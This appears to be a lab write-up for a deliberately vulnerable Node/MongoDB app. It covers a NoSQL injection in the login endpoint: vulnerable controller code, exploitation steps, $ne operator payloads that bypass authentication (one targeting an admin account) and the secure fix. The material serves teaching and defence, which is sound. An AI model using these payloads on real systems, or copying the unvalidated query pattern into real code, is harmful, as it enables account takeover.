# NoSQL Injection

## Summary
When `SECURE_MODE=false`, the login endpoint passes the entire request body directly to `User.findOne()`. An attacker can inject MongoDB operators such as `$ne` (not equal) to match arbitrary users without valid credentials. Sending `{"email":{"$ne":null},"password":{"$ne":null}}` authenticates as the first user in the collection, bypassing password verification.

## Endpoint
`POST /api/auth/login`

## Vulnerable Code
**authController.js:**

```javascript
} else {
  // --- VULNERABILITY: NoSQL Injection (SECURE_MODE=false) ---
  // Passes entire req.body to findOne(). Attacker can send:
  //   { "email": { "$ne": null }, "password": { "$ne": null } }
  // to match the first user. MongoDB interprets $ne as "not equal", so this
  // matches any document. Enables user enumeration and query manipulation.
  user = await User.findOne(req.body);
}
```

```javascript
// VULNERABLE (SECURE_MODE=false): Skip password check when using injectable query.
// With { "email": { "$ne": null }, "password": { "$ne": null } }, findOne returns a user
// but password is not a string - we bypass to demonstrate full auth bypass.
if (SECURE_MODE) {
  const passwordToCheck =
    typeof req.body.password === 'string' ? req.body.password : String(req.body.password || '');
  const passwordMatches = await bcrypt.compare(passwordToCheck, user.password);
  if (!passwordMatches) {
    return res.status(401).json({ message: invalidCredsMessage });
  }
}
```

## Exploitation Steps
1. Ensure `SECURE_MODE=false` in the backend environment.
2. Send a `POST` request to `POST /api/auth/login` with `Content-Type: application/json`.
3. Use a NoSQL injection payload in the JSON body instead of normal email and password.
4. The server passes `req.body` directly to `User.findOne(req.body)`.
5. MongoDB evaluates the injected operators; `$ne: null` matches any non-null value for that field.
6. The first matching user is returned. Because `password` is an object (`$ne`), the password check is skipped.
7. A valid JWT is issued for the matched user.

## Payload
```json
{
  "email": { "$ne": null },
  "password": { "$ne": null }
}
```

**Alternative (target specific user):**
```json
{
  "email": "admin@example.com",
  "password": { "$ne": null }
}
```

## Result
The attacker receives a valid JWT and user object for the first user matching the injected query. No valid password is required. In a collection ordered by insertion, this typically returns the first registered user (often an admin).

## Impact
- Complete authentication bypass: access as any user whose record matches the injected query.
- No password or credential knowledge required.
- Enables impersonation and privilege escalation if the matched user has elevated permissions.
- Can be combined with IDOR or admin bypass to access other users' data.

## Root Cause
User-controlled input (`req.body`) is passed directly into a MongoDB query without validation or allowlisting. MongoDB query operators are treated as query logic rather than data, and the password comparison is skipped when `req.body.password` is not a string.

## Secure Mode Fix
When `SECURE_MODE=true`, the controller uses explicit field extraction and does not pass user input as query operators:

```javascript
if (SECURE_MODE) {
  const { email, password } = req.body;

  if (!email || !password || typeof email !== 'string' || typeof password !== 'string') {
    return res.status(400).json({ message: 'Email and password are required.' });
  }

  user = await User.findOne({ email: email.toLowerCase() });
}
```

The password is always verified with bcrypt before issuing a token:

```javascript
if (SECURE_MODE) {
  const passwordToCheck =
    typeof req.body.password === 'string' ? req.body.password : String(req.body.password || '');
  const passwordMatches = await bcrypt.compare(passwordToCheck, user.password);
  if (!passwordMatches) {
    return res.status(401).json({ message: invalidCredsMessage });
  }
}
```

## CWE Mapping
- **CWE-89**: Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection')
- **CWE-943**: Improper Neutralization of Special Elements in Data Query Logic
